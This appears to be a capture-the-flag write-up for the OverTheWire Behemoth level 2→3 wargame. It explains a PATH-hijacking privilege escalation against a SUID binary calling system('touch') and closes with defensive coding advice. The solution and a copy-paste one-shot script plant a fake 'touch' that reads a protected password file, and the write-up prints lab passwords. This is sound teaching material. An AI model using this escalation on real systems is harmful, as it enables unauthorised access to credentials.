---
title: "OverTheWire Behemoth — Level 2 → 3"
description: "A step by step tutorial for OverTheWire Behemoth Level 2 → 3."
pubDate: "2024-09-02"
slug: "overTheWire-Behemoth-Level-2-to-3"
category: "Pwn"
series: "behemoth"
seriesOrder: 3
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "priv-esc", "suid", "ltrace-strace", "ssh"]
officialUrl: "https://overthewire.org/wargames/behemoth/behemoth3.html"
comments: true
readingTime: 4
---

## Login

Log in as **behemoth2** using the password you obtained from Level 1 → 2.

```bash
ssh behemoth2@behemoth.labs.overthewire.org -p 2221
# password: eimahquuof
```

---

## Task

The binary **`/behemoth/behemoth2`** uses `system("touch <pid>")`.
Our goal is to hijack the program’s call to `touch` so that it runs our own script instead, revealing the password for **behemoth3**.

---

## A little bit of Theory

When a compiled C program calls `system("touch <pid>")`, it does not invoke the `touch` binary directly via the kernel `execve(2)` syscall. Instead, glibc's `system()` implementation forks a child process and runs `/bin/sh -c "touch <pid>"`. That intermediate shell introduces two trust boundaries that privileged SUID programs must handle carefully:

1. **SUID credential propagation (`ruid` vs. `euid`):** Because `/behemoth/behemoth2` is owned by `behemoth3` with the setuid (`u+s`) bit set, the Linux kernel sets the process's **effective user ID (`euid`)** to `behemoth3` while keeping the **real user ID (`ruid`)** as `behemoth2`. If the child shell preserves elevated privileges—or if the binary aligns `ruid` and `euid` via `setreuid()` before `system()`—commands launched by that shell inherit `behemoth3` file-access rights, including permission to read `/etc/behemoth_pass/behemoth3`. (Historically, `/bin/sh` linked to `bash` dropped `euid` unless `-p` was passed, whereas `dash` preserved it; relying on shell implementation details is fragile either way.)
2. **Unqualified executable lookup via `$PATH`:** Because `"touch"` is a bare command name rather than an absolute path like `/usr/bin/touch`, the shell searches each colon-separated directory in the caller's `$PATH` environment variable from left to right. The first executable file named `touch` wins.

```text
/behemoth/behemoth2 (euid=behemoth3)
   │
   └─► system("touch <pid>")
          │
          └─► /bin/sh -c "touch <pid>"
                 │
                 ├─► searches PATH left-to-right:
                 │     [1] /tmp/fake/touch   ◄── matched first (custom script)
                 │     [2] /usr/bin/touch    (never reached)
                 │
                 └─► execve("/tmp/fake/touch", ...) with euid=behemoth3
```

Because environment variables (`PATH`, `IFS`) live in the caller-supplied process stack passed across `execve`, an unprivileged caller can prepend a custom directory such as `/tmp/fake` to `$PATH` and place a script named `touch` inside it. In software-security terminology, this is an **untrusted search path** issue (**PATH hijacking**, CWE-426).

### Companion inspection with `strings` and `readelf`

While `ltrace` confirms the dynamic `system()` library call at runtime, static inspection tools help verify what else the binary links against before execution:

* `strings /behemoth/behemoth2` quickly surfaces hardcoded format templates (such as `touch %d`) and diagnostic messages without running the target.
* `readelf -s /behemoth/behemoth2` (or `objdump -d -M intel /behemoth/behemoth2`) shows imported libc symbols such as `system`, `getpid`, `snprintf`, or `setreuid`, clarifying how arguments are constructed before spawning the shell.




---

## Solution

1. **Confirm program behavior with ltrace**

   ```bash
   ltrace ./behemoth2
   ```

   You’ll see a call like:

   ```
   system("touch 17924")
   ```

   confirming it tries to execute `touch`.

2. **Create a fake `touch`**

   ```bash
   mkdir /tmp/fake
   cd /tmp/fake
   echo "cat /etc/behemoth_pass/behemoth3" > touch
   chmod 777 touch
   ```

3. **Prepend our directory to PATH**

   ```bash
   export PATH=/tmp/fake:$PATH
   ```

4. **Run the vulnerable binary**

   ```bash
   /behemoth/behemoth2
   ```

   Since `$PATH` points to our fake script first, it executes our `touch`, which prints the next password.

---

## Password

> This is the password from my run; if yours differs, use the one your terminal printed.

```
nietiediel
```

---

## Troubleshooting

* **Still calling real touch** → Make sure `/tmp/fake` is the **first** entry in `$PATH` (`echo $PATH` to verify), and check that there is no typo in the exported variable name.
* **Permission denied** → Ensure your fake `touch` is executable (`chmod +x touch` or `chmod 755 touch`). Notice that `chmod 755` is preferable to `777` on multi-user systems so other local users cannot modify your script.
* **Shell script fails with `Exec format error`** → If `/bin/sh` refuses to execute a headerless script on a stricter environment, prepend a `#!/bin/sh` shebang as the first line before `cat /etc/behemoth_pass/behemoth3`.
* **No output** → Your fake script must only contain `cat /etc/behemoth_pass/behemoth3`, and you can verify `ls -l /behemoth/behemoth2` to confirm the SUID bit is set.

---

## Defensive takeaway: Avoiding shell invocation and `$PATH` trust

This class of bug disappears when privileged programs avoid delegating simple filesystem tasks to a shell and stop trusting caller-inherited search paths:

1. **Use native syscalls instead of `system()`:** Creating an empty file or updating its timestamps does not require spawning `/bin/sh` or `touch`. Calling `open(path, O_WRONLY | O_CREAT | O_NOFOLLOW, 0600)` followed by `utimensat()` and `close()` performs the operation directly in the kernel with zero shell parsing and zero `$PATH` lookup.
2. **Use `execve()` with absolute paths when a child process is truly required:** Never pass bare command names to `execlp()`, `execvp()`, or `system()`. Specify an explicit binary path such as `/usr/bin/touch` via `execve()`, pass a minimal sanitized `envp` array (or reset `PATH` to `_CS_PATH`), and drop elevated privileges with `setgid()` / `setuid()` before running external helpers.
3. **Prefer Linux capabilities or dedicated service accounts over SUID:** Modern Linux distributions minimize SUID binaries altogether, isolating privileged operations behind `systemd` services or narrow POSIX capabilities rather than crossing an `execve` trust boundary with caller-controlled environment variables.


---

## Copy-paste quick run (one shot)

```bash
ssh behemoth2@behemoth.labs.overthewire.org -p 2221
# password: eimahquuof

mkdir /tmp/fake && cd /tmp/fake
echo "cat /etc/behemoth_pass/behemoth3" > touch
chmod 777 touch
export PATH=/tmp/fake:$PATH

/behemoth/behemoth2
# → should print password for behemoth3
```

---

**Congrats 🎉** You hijacked the `system()` call by overriding `$PATH`, tricked the binary into running your fake `touch`, and obtained the password for **behemoth3**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

